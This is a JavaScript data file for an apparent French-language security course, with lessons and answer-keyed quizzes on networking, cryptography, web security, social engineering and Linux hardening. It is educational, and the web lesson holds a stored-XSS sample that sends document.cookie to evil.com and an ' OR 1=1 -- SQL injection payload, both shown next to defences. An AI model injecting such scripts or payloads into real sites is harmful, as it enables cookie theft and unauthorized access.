/**
 * CyberLearn — Données des modules, leçons et quiz.
 *
 * Chaque module contient :
 *  - id, icon, title, desc
 *  - lessons[] avec sections (heading, text?, code?, list?)
 *  - quiz[] avec q, options[], answer (index), explanation
 */

export const MODULES = [
  {
    id: 'network',
    icon: '🌐',
    title: 'Sécurité réseau',
    desc: 'Protocoles, pare-feu, VPN et détection d\'intrusions.',
    lessons: [
      {
        title: 'Le modèle OSI et TCP/IP',
        sections: [
          {
            heading: 'Le modèle en couches',
            text: 'Le modèle OSI divise les communications réseau en 7 couches : Physique, Liaison, Réseau, Transport, Session, Présentation et Application. Chaque couche a un rôle précis et ses propres vulnérabilités.',
          },
          {
            heading: 'TCP/IP en pratique',
            text: 'Le modèle TCP/IP, plus pragmatique, comporte 4 couches. Le protocole TCP assure une communication fiable par un mécanisme de poignée de main en trois étapes (SYN, SYN-ACK, ACK).',
            code: `# Scanner les ports ouverts d'un hôte
nmap -sT 192.168.1.1

# Scanner avec détection de services
nmap -sV -p 1-1000 192.168.1.1`,
          },
          {
            heading: 'Points clés',
            list: [
              'Chaque couche peut être ciblée par des attaques spécifiques',
              'L\'encapsulation ajoute un en-tête à chaque couche, mais ne chiffre pas les données',
              'ARP spoofing cible la couche 2, IP spoofing la couche 3',
              'Les pare-feu filtrent principalement aux couches 3 et 4',
            ],
          },
        ],
      },
      {
        title: 'Pare-feu et filtrage',
        sections: [
          {
            heading: 'Principe du pare-feu',
            text: 'Un pare-feu contrôle le trafic réseau en appliquant des règles de filtrage. Il peut être matériel ou logiciel, et opère au niveau des paquets (stateless), des sessions (stateful) ou des applications (proxy).',
          },
          {
            heading: 'Configuration iptables',
            text: 'Sous Linux, iptables permet de définir des règles de filtrage précises :',
            code: `# Bloquer tout le trafic entrant par défaut
iptables -P INPUT DROP

# Autoriser le SSH
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# Autoriser les connexions établies
iptables -A INPUT -m state --state ESTABLISHED -j ACCEPT`,
          },
          {
            heading: 'Bonnes pratiques',
            list: [
              'Appliquer le principe du moindre privilège',
              'Journaliser les connexions refusées',
              'Mettre à jour régulièrement les règles',
              'Segmenter le réseau en zones (DMZ, LAN, WAN)',
            ],
          },
        ],
      },
      {
        title: 'VPN et tunnels chiffrés',
        sections: [
          {
            heading: 'Qu\'est-ce qu\'un VPN ?',
            text: 'Un VPN (Virtual Private Network) crée un tunnel chiffré entre deux points du réseau, protégeant les données en transit contre l\'interception. Les protocoles principaux sont OpenVPN, WireGuard et IPSec.',
          },
          {
            heading: 'WireGuard',
            text: 'WireGuard est un protocole VPN moderne, plus rapide et plus simple qu\'OpenVPN :',
            code: `# Configuration serveur WireGuard
[Interface]
Address = 10.0.0.1/24
ListenPort = 51820
PrivateKey = <clé_privée_serveur>

[Peer]
PublicKey = <clé_publique_client>
AllowedIPs = 10.0.0.2/32`,
          },
          {
            heading: 'À retenir',
            list: [
              'Un VPN ne rend pas anonyme — il déplace la confiance',
              'IPSec fonctionne en mode tunnel ou transport',
              'WireGuard utilise Curve25519 pour l\'échange de clés',
              'Toujours vérifier que le DNS ne fuit pas hors du tunnel',
            ],
          },
        ],
      },
    ],
    quiz: [
      { q: 'Combien de couches possède le modèle OSI ?', options: ['4', '5', '7', '9'], answer: 2, explanation: 'Le modèle OSI comporte 7 couches : Physique, Liaison, Réseau, Transport, Session, Présentation et Application.' },
      { q: 'Quel type de pare-feu suit l\'état des connexions ?', options: ['Stateless', 'Stateful', 'Proxy', 'WAF'], answer: 1, explanation: 'Un pare-feu stateful maintient une table des connexions actives et prend des décisions basées sur le contexte de la session.' },
      { q: 'Quel protocole VPN utilise Curve25519 ?', options: ['OpenVPN', 'IPSec', 'PPTP', 'WireGuard'], answer: 3, explanation: 'WireGuard utilise Curve25519 pour l\'échange de clés, ChaCha20 pour le chiffrement et Poly1305 pour l\'authentification.' },
      { q: 'L\'ARP spoofing cible quelle couche OSI ?', options: ['Couche 1', 'Couche 2', 'Couche 3', 'Couche 7'], answer: 1, explanation: 'L\'ARP spoofing cible la couche 2 (Liaison de données) en falsifiant les correspondances entre adresses MAC et IP.' },
      { q: 'Que fait la commande "iptables -P INPUT DROP" ?', options: ['Supprime toutes les règles', 'Bloque tout le trafic entrant par défaut', 'Bloque le port 80', 'Désactive le pare-feu'], answer: 1, explanation: 'L\'option -P définit la politique par défaut. INPUT DROP bloque tout le trafic entrant qui ne correspond à aucune règle d\'autorisation.' },
    ],
  },

  {
    id: 'crypto',
    icon: '🔐',
    title: 'Cryptographie',
    desc: 'Chiffrement symétrique, asymétrique, hachage et signatures.',
    lessons: [
      {
        title: 'Chiffrement symétrique',
        sections: [
          { heading: 'Principe', text: 'Le chiffrement symétrique utilise la même clé pour chiffrer et déchiffrer. C\'est rapide et efficace pour de grands volumes de données, mais le partage de la clé est un défi majeur.' },
          {
            heading: 'AES en pratique',
            text: 'AES (Advanced Encryption Standard) est le standard actuel, avec des tailles de clé de 128, 192 ou 256 bits :',
            code: `# Chiffrer un fichier avec AES-256-CBC
openssl enc -aes-256-cbc -salt -pbkdf2 \\
  -in secret.txt -out secret.enc

# Déchiffrer
openssl enc -d -aes-256-cbc -pbkdf2 \\
  -in secret.enc -out secret.txt`,
          },
          {
            heading: 'Modes de fonctionnement',
            list: [
              'ECB — dangereux, chaque bloc est chiffré indépendamment',
              'CBC — chaque bloc dépend du précédent via un XOR',
              'GCM — mode authentifié, assure confidentialité et intégrité',
              'CTR — transforme un chiffrement par blocs en flux',
            ],
          },
        ],
      },
      {
        title: 'Chiffrement asymétrique',
        sections: [
          { heading: 'Clés publique et privée', text: 'Le chiffrement asymétrique utilise une paire de clés mathématiquement liées. La clé publique chiffre, la clé privée déchiffre. Cela résout le problème de distribution des clés du chiffrement symétrique.' },
          {
            heading: 'RSA et les courbes elliptiques',
            text: 'RSA repose sur la difficulté de factoriser le produit de deux grands nombres premiers. Les courbes elliptiques (ECC) offrent une sécurité équivalente avec des clés bien plus courtes :',
            code: `# Générer une paire de clés RSA 4096 bits
openssl genrsa -out private.pem 4096
openssl rsa -in private.pem -pubout -out public.pem

# Générer une clé EC (courbe P-256)
openssl ecparam -genkey -name prime256v1 \\
  -out ec_private.pem`,
          },
          {
            heading: 'À retenir',
            list: [
              'RSA 3072 bits ≈ ECC 256 bits en sécurité (environ 128 bits)',
              'L\'asymétrique est 1000× plus lent que le symétrique',
              'TLS utilise l\'asymétrique pour l\'échange de clés, puis le symétrique',
              'La cryptographie post-quantique prépare l\'après-RSA',
            ],
          },
        ],
      },
      {
        title: 'Hachage et signatures',
        sections: [
          { heading: 'Fonctions de hachage', text: 'Une fonction de hachage produit une empreinte de taille fixe à partir de données de taille variable. Elle est à sens unique et résistante aux collisions. Les usages : vérification d\'intégrité, stockage de mots de passe, signatures.' },
          {
            heading: 'Exemples',
            code: `# Calculer un hash SHA-256
echo -n "mot_de_passe" | sha256sum

# Hash avec sel pour un mot de passe (bcrypt)
python3 -c "import bcrypt; \\
  print(bcrypt.hashpw(b'mdp', bcrypt.gensalt()))"`,
          },
          { heading: 'Signatures numériques', text: 'Une signature numérique combine hachage et chiffrement asymétrique : on hache le message, puis on chiffre le hash avec sa clé privée. Le destinataire vérifie avec la clé publique.' },
          {
            heading: 'Algorithmes courants',
            list: [
              'MD5 — obsolète, collisions trouvées',
              'SHA-1 — déprécié depuis 2017',
              'SHA-256 — standard actuel',
              'bcrypt/scrypt/Argon2 — pour les mots de passe',
            ],
          },
        ],
      },
    ],
    quiz: [
      { q: 'Quel mode AES est considéré comme dangereux ?', options: ['GCM', 'CBC', 'ECB', 'CTR'], answer: 2, explanation: 'Le mode ECB chiffre chaque bloc indépendamment, ce qui peut révéler des motifs dans les données (comme le montre le célèbre exemple du pingouin ECB).' },
      { q: 'RSA 3072 bits offre une sécurité équivalente à :', options: ['ECC 128 bits', 'ECC 256 bits', 'ECC 512 bits', 'ECC 1024 bits'], answer: 1, explanation: 'Grâce aux propriétés mathématiques des courbes elliptiques, ECC 256 bits offre une sécurité comparable à RSA 3072 bits avec des clés beaucoup plus courtes.' },
      { q: 'Quel algorithme de hachage est recommandé pour les mots de passe ?', options: ['MD5', 'SHA-256', 'SHA-1', 'Argon2'], answer: 3, explanation: 'Argon2 (vainqueur de la Password Hashing Competition 2015) est conçu spécialement pour le hachage de mots de passe, avec un coût mémoire et temps ajustable.' },
      { q: 'Que combine une signature numérique ?', options: ['Deux clés symétriques', 'Hachage et chiffrement asymétrique', 'Deux fonctions de hachage', 'VPN et chiffrement'], answer: 1, explanation: 'On hache le message pour obtenir une empreinte fixe, puis on chiffre cette empreinte avec la clé privée de l\'expéditeur.' },
      { q: 'Pourquoi TLS utilise-t-il les deux types de chiffrement ?', options: ['Par redondance de sécurité', 'L\'asymétrique échange la clé, le symétrique chiffre les données', 'Le symétrique n\'est pas assez sûr seul', 'C\'est une obligation légale'], answer: 1, explanation: 'L\'asymétrique est trop lent pour chiffrer tout le flux. TLS l\'utilise pour échanger en sécurité une clé symétrique de session, puis chiffre les données avec cette clé.' },
    ],
  },

  {
    id: 'web',
    icon: '🕸',
    title: 'Sécurité web',
    desc: 'XSS, injection SQL, CSRF, en-têtes de sécurité et OWASP.',
    lessons: [
      {
        title: 'Injection SQL',
        sections: [
          { heading: 'Le problème', text: 'Une injection SQL survient quand des entrées utilisateur sont insérées directement dans une requête SQL sans validation. L\'attaquant peut lire, modifier ou supprimer des données, voire prendre le contrôle du serveur.' },
          {
            heading: 'Exemple d\'attaque',
            code: `-- Requête vulnérable
SELECT * FROM users
WHERE username = '$input' AND password = '$pass'

-- L'attaquant entre : ' OR 1=1 --
-- La requête devient :
SELECT * FROM users
WHERE username = '' OR 1=1 --' AND password = ''`,
          },
          {
            heading: 'Protection',
            text: 'Toujours utiliser des requêtes paramétrées (prepared statements) :',
            code: `# Python — sécurisé
cursor.execute(
  "SELECT * FROM users WHERE username = %s",
  (username,)
)

# JAMAIS :
cursor.execute(
  f"SELECT * FROM users WHERE username = '{username}'"
)`,
          },
          {
            heading: 'Défenses complémentaires',
            list: [
              'Principe du moindre privilège pour le compte BDD',
              'Validation et assainissement des entrées côté serveur',
              'Utilisation d\'un ORM pour abstraire les requêtes',
              'WAF (Web Application Firewall) en couche supplémentaire',
            ],
          },
        ],
      },
      {
        title: 'Cross-Site Scripting (XSS)',
        sections: [
          { heading: 'Types de XSS', text: 'Le XSS permet d\'injecter du JavaScript malveillant dans une page web. Il existe trois variantes : réfléchi (dans l\'URL), stocké (en base de données) et basé sur le DOM (manipulation côté client).' },
          {
            heading: 'Exemple de XSS stocké',
            code: `<!-- Commentaire malveillant stocké en BDD -->
<script>
  fetch('https://evil.com/steal?cookie='
    + document.cookie)
</script>

<!-- Chaque visiteur exécute ce script -->`,
          },
          {
            heading: 'Protection',
            text: 'L\'encodage des sorties est la défense principale :',
            code: `// Échapper le HTML
function escapeHtml(str) {
  return str.replace(/[&<>"']/g, c => ({
    '&': '&amp;', '<': '&lt;',
    '>': '&gt;', '"': '&quot;',
    "'": '&#39;'
  })[c]);
}`,
          },
          {
            heading: 'En-têtes de sécurité',
            list: [
              'Content-Security-Policy — contrôle les sources de scripts',
              'X-Content-Type-Options: nosniff',
              'HttpOnly et Secure sur les cookies',
              'SameSite=Strict pour les cookies de session',
            ],
          },
        ],
      },
      {
        title: 'CSRF et en-têtes de sécurité',
        sections: [
          { heading: 'Cross-Site Request Forgery', text: 'Le CSRF exploite la confiance qu\'un site accorde au navigateur de l\'utilisateur. L\'attaquant forge une requête que le navigateur exécute avec les cookies de la victime, réalisant une action à son insu.' },
          {
            heading: 'Protection CSRF',
            code: `<!-- Token CSRF dans un formulaire -->
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token"
    value="a1b2c3d4e5f6...">
  <input name="amount" value="100">
  <button type="submit">Envoyer</button>
</form>`,
          },
          {
            heading: 'En-têtes HTTP de sécurité',
            text: 'Les en-têtes HTTP sont une couche de défense essentielle :',
            code: `# Configuration recommandée (nginx)
add_header Content-Security-Policy
  "default-src 'self'; script-src 'self'";
add_header X-Frame-Options "DENY";
add_header X-Content-Type-Options "nosniff";
add_header Strict-Transport-Security
  "max-age=63072000; includeSubDomains";
add_header Referrer-Policy "strict-origin";`,
          },
          {
            heading: 'OWASP Top 10',
            list: [
              'Contrôle d\'accès défaillant (n°1 en 2021)',
              'Défauts cryptographiques',
              'Injection (SQL, XSS, LDAP…)',
              'Conception non sécurisée',
              'Mauvaise configuration de sécurité',
            ],
          },
        ],
      },
    ],
    quiz: [
      { q: 'Quelle est la meilleure protection contre l\'injection SQL ?', options: ['Échapper les guillemets', 'Requêtes paramétrées', 'Un pare-feu', 'Chiffrer la BDD'], answer: 1, explanation: 'Les requêtes paramétrées (prepared statements) séparent le code SQL des données, rendant l\'injection impossible structurellement.' },
      { q: 'Quel type de XSS est stocké en base de données ?', options: ['XSS réfléchi', 'XSS stocké', 'XSS basé sur le DOM', 'XSS passif'], answer: 1, explanation: 'Le XSS stocké (ou persistant) est sauvegardé côté serveur et affiché à chaque visiteur, ce qui le rend le plus dangereux des trois types.' },
      { q: 'Que protège un token CSRF ?', options: ['Contre le vol de mot de passe', 'Contre les requêtes forgées par un site tiers', 'Contre l\'injection SQL', 'Contre le sniffing réseau'], answer: 1, explanation: 'Le token CSRF est un secret unique par session que l\'attaquant ne peut pas deviner, empêchant les requêtes forgées depuis un autre site.' },
      { q: 'Que fait l\'en-tête Strict-Transport-Security ?', options: ['Bloque les scripts', 'Force le HTTPS', 'Empêche le clickjacking', 'Chiffre les cookies'], answer: 1, explanation: 'HSTS (HTTP Strict Transport Security) indique au navigateur de n\'utiliser que des connexions HTTPS, même si l\'utilisateur tape http://.' },
      { q: 'Quelle est la vulnérabilité n°1 du OWASP Top 10 (2021) ?', options: ['Injection', 'XSS', 'Contrôle d\'accès défaillant', 'Mauvaise configuration'], answer: 2, explanation: 'Le contrôle d\'accès défaillant est passé en tête du classement OWASP 2021, devant les défauts cryptographiques et l\'injection.' },
    ],
  },

  {
    id: 'social',
    icon: '🎭',
    title: 'Ingénierie sociale',
    desc: 'Phishing, manipulation psychologique et sensibilisation.',
    lessons: [
      {
        title: 'Psychologie de la manipulation',
        sections: [
          { heading: 'Principes de Cialdini', text: 'L\'ingénierie sociale exploite des biais cognitifs bien documentés. Robert Cialdini a identifié six principes d\'influence que les attaquants utilisent : réciprocité, engagement, preuve sociale, autorité, rareté et sympathie.' },
          {
            heading: 'Techniques courantes',
            list: [
              'Pretexting — créer un scénario crédible pour obtenir de l\'information',
              'Tailgating — suivre quelqu\'un dans une zone sécurisée',
              'Baiting — abandonner un support infecté (clé USB)',
              'Quid pro quo — offrir un service en échange d\'accès',
            ],
          },
          { heading: 'Exemple réel', text: 'En 2020, l\'attaque contre Twitter a commencé par un appel téléphonique à un employé. L\'attaquant s\'est fait passer pour un collègue du service informatique et a obtenu les identifiants d\'accès à l\'outil d\'administration interne.' },
        ],
      },
      {
        title: 'Phishing et hameçonnage',
        sections: [
          { heading: 'Types de phishing', text: 'Le phishing se décline en plusieurs variantes selon le vecteur et le ciblage : email (le plus courant), spear phishing (ciblé), whaling (dirigeants), smishing (SMS), vishing (téléphone).' },
          {
            heading: 'Indices de détection',
            list: [
              'Adresse d\'expédition suspecte (micros0ft-support.com)',
              'Urgence artificielle (« votre compte sera supprimé dans 24 h »)',
              'Liens raccourcis ou trompeurs (hover avant de cliquer)',
              'Pièces jointes inattendues (.exe, .scr, macro Office)',
              'Fautes de grammaire ou de style inhabituelles',
              'Demande d\'informations sensibles par email',
            ],
          },
          { heading: 'Défenses techniques', text: 'SPF, DKIM et DMARC sont trois protocoles qui authentifient les emails et limitent l\'usurpation d\'identité. Combinés à une formation régulière des utilisateurs, ils réduisent considérablement le risque.' },
        ],
      },
      {
        title: 'Sensibilisation et culture sécurité',
        sections: [
          { heading: 'Programme de sensibilisation', text: 'Une culture de sécurité ne se décrète pas, elle se construit. Les programmes efficaces combinent formation initiale, exercices réguliers (simulations de phishing), communication continue et récompenses positives.' },
          {
            heading: 'Bonnes pratiques',
            list: [
              'Vérifier l\'identité de tout demandeur d\'accès inhabituel',
              'Ne jamais partager ses identifiants, même avec le « support »',
              'Signaler les emails suspects plutôt que de les ignorer',
              'Appliquer le principe « Trust but verify »',
              'Utiliser l\'authentification multifacteur partout',
            ],
          },
          { heading: 'Métriques', text: 'Mesurez l\'efficacité : taux de clic sur les simulations de phishing, temps de signalement, nombre de signalements spontanés. L\'objectif n\'est pas zéro clic, mais une amélioration continue et une culture du signalement.' },
        ],
      },
    ],
    quiz: [
      { q: 'Quel principe de Cialdini exploite la phrase « offre limitée, plus que 2 places » ?', options: ['Réciprocité', 'Autorité', 'Rareté', 'Preuve sociale'], answer: 2, explanation: 'Le principe de rareté pousse à agir vite par peur de manquer une opportunité. Les attaquants l\'utilisent avec des délais urgents et des quantités limitées.' },
      { q: 'Comment s\'appelle un phishing ciblant spécifiquement un dirigeant ?', options: ['Spear phishing', 'Whaling', 'Smishing', 'Vishing'], answer: 1, explanation: 'Le whaling (« chasse à la baleine ») cible les cadres dirigeants avec des messages très personnalisés, souvent en simulant un partenaire ou un avocat.' },
      { q: 'Quels protocoles authentifient les emails ?', options: ['TLS, SSL, HTTPS', 'SPF, DKIM, DMARC', 'AES, RSA, ECC', 'TCP, UDP, ICMP'], answer: 1, explanation: 'SPF vérifie l\'IP d\'envoi, DKIM ajoute une signature cryptographique, et DMARC définit la politique à appliquer si les vérifications échouent.' },
      { q: 'Quelle attaque consiste à suivre quelqu\'un dans une zone sécurisée ?', options: ['Phishing', 'Pretexting', 'Tailgating', 'Baiting'], answer: 2, explanation: 'Le tailgating (ou piggybacking) consiste à profiter de l\'ouverture d\'une porte sécurisée par une personne autorisée pour entrer sans badge.' },
      { q: 'Quel est l\'objectif d\'une simulation de phishing en entreprise ?', options: ['Punir les employés imprudents', 'Tester le pare-feu', 'Améliorer la culture du signalement', 'Trouver des vulnérabilités techniques'], answer: 2, explanation: 'L\'objectif n\'est pas de piéger mais d\'éduquer. Les simulations mesurent et améliorent la capacité de l\'organisation à détecter et signaler les tentatives.' },
    ],
  },

  {
    id: 'system',
    icon: '🖥',
    title: 'Sécurité des systèmes',
    desc: 'Durcissement Linux, gestion des accès et journalisation.',
    lessons: [
      {
        title: 'Durcissement Linux',
        sections: [
          { heading: 'Principes de base', text: 'Durcir un système, c\'est réduire sa surface d\'attaque en supprimant le superflu et en verrouillant ce qui reste. On désactive les services inutiles, on met à jour régulièrement, on applique le moindre privilège.' },
          {
            heading: 'Actions essentielles',
            code: `# Mettre à jour le système
sudo apt update && sudo apt upgrade -y

# Lister les services actifs
systemctl list-units --type=service --state=running

# Désactiver un service inutile
sudo systemctl disable --now cups

# Configurer les mises à jour automatiques
sudo apt install unattended-upgrades
sudo dpkg-reconfigure unattended-upgrades`,
          },
          {
            heading: 'Checklist de durcissement',
            list: [
              'Désactiver le login root par SSH',
              'Utiliser des clés SSH au lieu de mots de passe',
              'Configurer fail2ban pour bloquer le bruteforce',
              'Activer le chiffrement complet du disque (LUKS)',
              'Mettre en place AppArmor ou SELinux',
            ],
          },
        ],
      },
      {
        title: 'Gestion des accès et permissions',
        sections: [
          { heading: 'Utilisateurs et groupes', text: 'Linux gère les accès avec un système de propriétaires, groupes et permissions (rwx). Le principe du moindre privilège impose de ne donner que les droits strictement nécessaires à chaque utilisateur et processus.' },
          {
            heading: 'Permissions en pratique',
            code: `# Voir les permissions
ls -la /etc/shadow
-rw-r----- 1 root shadow 1.2K ...

# Modifier les permissions
chmod 750 /opt/app        # rwxr-x---
chown www-data:www-data /var/www

# Configurer sudo avec précision
# /etc/sudoers.d/deploy
deploy ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart app`,
          },
          {
            heading: 'Bonnes pratiques',
            list: [
              'Pas de shell interactif pour les comptes de service',
              'Sudoers : autoriser des commandes précises, pas ALL',
              'Auditer régulièrement les comptes et les groupes',
              'Utiliser des ACL POSIX pour les permissions fines',
              'Implémenter le PAM pour l\'authentification multifacteur',
            ],
          },
        ],
      },
      {
        title: 'Journalisation et détection',
        sections: [
          { heading: 'Pourquoi journaliser ?', text: 'Les logs sont les yeux et les oreilles d\'un système. Sans eux, une intrusion peut rester invisible pendant des mois. La journalisation doit être centralisée, intègre et analysée en temps réel.' },
          {
            heading: 'Configuration',
            code: `# Consulter les logs système
journalctl -u sshd --since "1 hour ago"

# Surveiller les connexions SSH échouées
grep "Failed password" /var/log/auth.log

# Envoyer les logs à un serveur central (rsyslog)
# /etc/rsyslog.d/remote.conf
*.* @@logserver.local:514`,
          },
          {
            heading: 'Outils de détection',
            list: [
              'OSSEC / Wazuh — HIDS open source',
              'auditd — audit système Linux',
              'Suricata / Snort — IDS/IPS réseau',
              'ELK Stack — centralisation et analyse des logs',
              'YARA — détection de malwares par règles',
            ],
          },
        ],
      },
    ],
    quiz: [
      { q: 'Quelle est la première action de durcissement d\'un serveur ?', options: ['Installer un antivirus', 'Mettre à jour le système', 'Changer le fond d\'écran', 'Installer Docker'], answer: 1, explanation: 'La mise à jour corrige les vulnérabilités connues. C\'est la première et la plus importante action de durcissement, à faire avant toute autre configuration.' },
      { q: 'Que signifie la permission 750 ?', options: ['Lecture seule pour tous', 'rwx pour le propriétaire, rx pour le groupe, rien pour les autres', 'Accès total pour tous', 'Écriture seule'], answer: 1, explanation: '750 = 7(rwx) pour le propriétaire, 5(r-x) pour le groupe, 0(---) pour les autres. C\'est un bon compromis pour un répertoire applicatif.' },
      { q: 'Quel outil bloque les tentatives de bruteforce SSH ?', options: ['iptables seul', 'fail2ban', 'nmap', 'Wireshark'], answer: 1, explanation: 'fail2ban surveille les logs d\'authentification et bannit temporairement les IP qui échouent trop de fois, via des règles iptables dynamiques.' },
      { q: 'Pourquoi centraliser les logs ?', options: ['Pour économiser l\'espace disque', 'Pour que l\'attaquant ne puisse pas les supprimer localement', 'Pour respecter le RGPD', 'Pour accélérer le système'], answer: 1, explanation: 'Si un attaquant compromet un serveur, il peut effacer les logs locaux. Des logs centralisés sur un serveur séparé préservent les preuves.' },
      { q: 'Quel est le rôle de SELinux ?', options: ['Chiffrer le disque', 'Contrôle d\'accès obligatoire (MAC)', 'Pare-feu applicatif', 'Antivirus'], answer: 1, explanation: 'SELinux (Security-Enhanced Linux) implémente un contrôle d\'accès obligatoire qui confine les processus, limitant les dégâts même en cas de compromission.' },
    ],
  },
];
